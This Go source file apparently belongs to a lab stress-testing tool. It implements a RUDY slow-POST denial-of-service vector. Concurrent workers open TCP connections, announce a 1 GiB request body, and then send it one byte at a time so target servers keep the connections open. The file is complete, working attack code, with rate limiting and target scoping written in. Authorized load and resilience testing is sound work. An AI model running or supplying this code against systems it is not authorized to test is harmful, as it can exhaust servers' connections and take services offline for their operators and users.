package stress

import (
	"context"
	"errors"
	"fmt"
	"net"
	"sync"
	"sync/atomic"
	"time"
)

const (
	// slowPostDefaultChunk is the default number of body bytes dribbled per
	// tick (PayloadSize overrides it, capped at slowPostMaxChunk).
	slowPostDefaultChunk = 1
	slowPostMaxChunk     = 256
	// slowPostContentLength is the deliberately huge body the request
	// announces up front; only a few bytes are ever sent.
	slowPostContentLength = int64(1 << 30)
	// slowPostDefaultInterval is the default gap between body dribbles.
	slowPostDefaultInterval = 2 * time.Second
)

// runSlowPost implements the RUDY (slow POST) vector: every worker opens a
// TCP connection to a scoped ip:port target, sends a complete HTTP POST
// request head with a huge Content-Length, then dribbles small body chunks
// while holding the connection open until the run ends. It uses ordinary
// sockets from the lab host's real source address (no raw sockets, no
// spoofing). MaxRequests counts connection attempts, like slowloris.
//
// interval is a parameter so tests can use a short pacing without changing
// the production default used by RunVector.
func runSlowPost(ctx context.Context, cfg VectorConfig, interval time.Duration) (VectorStats, error) {
	if cfg.PayloadSize < 0 {
		return VectorStats{}, fmt.Errorf("stress: slowpost chunk size %d outside 1..%d", cfg.PayloadSize, slowPostMaxChunk)
	}
	chunkSize := cfg.PayloadSize
	if chunkSize == 0 {
		chunkSize = slowPostDefaultChunk
	}
	if chunkSize > slowPostMaxChunk {
		return VectorStats{}, fmt.Errorf("stress: slowpost chunk size %d outside 1..%d", chunkSize, slowPostMaxChunk)
	}
	if len(cfg.Targets) == 0 {
		return VectorStats{}, errors.New("stress: no targets")
	}
	if interval <= 0 {
		interval = slowPostDefaultInterval
	}

	targets := make([]string, 0, len(cfg.Targets))
	for _, t := range cfg.Targets {
		a, err := net.ResolveTCPAddr("tcp", t)
		if err != nil {
			return VectorStats{}, err
		}
		targets = append(targets, a.String())
	}

	limiter := newRateLimiter(cfg.RateLimit)
	runCtx, cancel := context.WithTimeout(ctx, cfg.Duration)
	defer cancel()
	start := time.Now()
	var attempts, sent, bytesSent, errCount atomic.Int64
	var next atomic.Uint64
	var wg sync.WaitGroup
	dialer := net.Dialer{Timeout: cfg.Timeout}
	chunk := randomPayload(chunkSize)

	for w := 0; w < cfg.Concurrency; w++ {
		wg.Add(1)
		go func() {
			defer wg.Done()
			for {
				if runCtx.Err() != nil {
					return
				}
				if !limiter.wait(runCtx) {
					return
				}
				if !reserve(&attempts, cfg.MaxRequests) {
					return
				}
				id := next.Add(1)
				tgt := targets[int(id-1)%len(targets)]
				conn, err := dialer.DialContext(runCtx, "tcp", tgt)
				if err != nil {
					errCount.Add(1)
					continue
				}
				// Complete request head with a large announced body. The body
				// itself is only dribbled, so the server keeps the request
				// slot (and connection) open waiting for the rest.
				head := fmt.Sprintf(
					"POST /%d HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: %d\r\nConnection: keep-alive\r\n\r\n",
					id, tgt, slowPostContentLength,
				)
				_ = conn.SetWriteDeadline(writeDeadline(runCtx, cfg.Timeout))
				n, err := conn.Write([]byte(head))
				if err != nil {
					errCount.Add(1)
					_ = conn.Close()
					continue
				}
				bytesSent.Add(int64(n))
				sent.Add(1)

				ticker := time.NewTicker(interval)
				keep := true
				for keep {
					select {
					case <-runCtx.Done():
						keep = false
					case <-ticker.C:
						_ = conn.SetWriteDeadline(writeDeadline(runCtx, cfg.Timeout))
						n, err := conn.Write(chunk)
						if err != nil {
							errCount.Add(1)
							keep = false
						} else {
							bytesSent.Add(int64(n))
						}
					}
				}
				ticker.Stop()
				_ = conn.Close()
			}
		}()
	}
	wg.Wait()
	return VectorStats{
		Vector:     "slowpost",
		Attempts:   attempts.Load(),
		Sent:       sent.Load(),
		Bytes:      bytesSent.Load(),
		Errors:     errCount.Load(),
		DurationMs: time.Since(start).Milliseconds(),
	}, nil
}

// writeDeadline returns now+timeout, capped by the run context deadline so a
// slow write cannot outlive the configured duration.
func writeDeadline(ctx context.Context, timeout time.Duration) time.Time {
	deadline := time.Now().Add(timeout)
	if dl, ok := ctx.Deadline(); ok && dl.Before(deadline) {
		deadline = dl
	}
	return deadline
}
